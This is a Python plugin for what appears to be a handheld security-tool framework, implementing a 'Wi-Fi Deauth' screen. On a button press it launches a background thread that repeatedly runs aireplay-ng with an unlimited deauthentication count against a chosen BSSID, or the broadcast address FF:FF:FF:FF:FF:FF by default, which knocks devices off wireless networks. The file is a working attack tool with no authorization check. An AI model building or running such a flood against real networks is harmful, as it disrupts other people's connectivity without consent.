import threading
from PIL import Image
from flint.core.tool import flint_tool
from flint.core.errors import FlintHWLimitationError
from flint.display.config import ScaledDraw


@flint_tool
class WifiDeauth:
    id = "wifi_deauth"
    name = "Wi-Fi Deauth"
    category = "WiFi"
    icon = ""  # fa-bolt

    def __init__(self):
        self._error: str | None = None
        self._running = False
        self._packets = 0
        self._bssid = ""
        self._log: list[str] = []

    def init(self, ctx) -> None:
        self._ctx = ctx
        self._error = None
        self._running = False
        self._packets = 0
        self._bssid = ""
        self._log = []
        try:
            ctx.hal.wifi_monitor_mode("wlan0")
        except FlintHWLimitationError as e:
            self._error = str(e)

    def deinit(self, ctx) -> None:
        self._running = False
        try:
            ctx.hal.wifi_disable_monitor_mode("wlan0")
        except Exception:
            pass

    def render(self, draw: ScaledDraw, img: Image.Image) -> None:
        draw.rectangle([0, 0, img.width, img.height], fill=(20, 5, 5))
        draw.text((4, 4), "Wi-Fi Deauth", fill=(255, 100, 100))

        if self._error:
            draw.text((4, 24), "Monitor mode unavailable:", fill=(255, 150, 50))
            for i, chunk in enumerate([self._error[j:j+40] for j in range(0, len(self._error), 40)][:3]):
                draw.text((4, 44 + i * 16), chunk, fill=(200, 120, 120))
            return

        draw.text((4, 24), f"BSSID: {self._bssid or '<not set>'}", fill=(200, 200, 200))
        draw.text((4, 44), f"Packets: {self._packets}", fill=(180, 255, 180))
        status = "RUNNING" if self._running else "STOPPED"
        draw.text((4, 62), f"Status: {status}", fill=(255, 255, 100) if self._running else (180, 180, 180))
        draw.text((4, 148), "OK=start/stop  BACK=exit", fill=(120, 120, 120))

    def on_key(self, ctx, key: str) -> None:
        if self._error:
            return
        if key == "OK":
            if self._running:
                self._running = False
            else:
                self._running = True
                t = threading.Thread(target=self._attack_worker, daemon=True)
                t.start()

    def _attack_worker(self) -> None:
        argv = ["aireplay-ng", "--deauth", "0", "-a", self._bssid or "FF:FF:FF:FF:FF:FF", "wlan0mon"]
        try:
            while self._running:
                code, out = self._ctx.hal.sys_exec(argv)
                self._packets += out.count("DeAuth")
        except Exception as e:
            self._log.append(str(e))
        finally:
            self._running = False
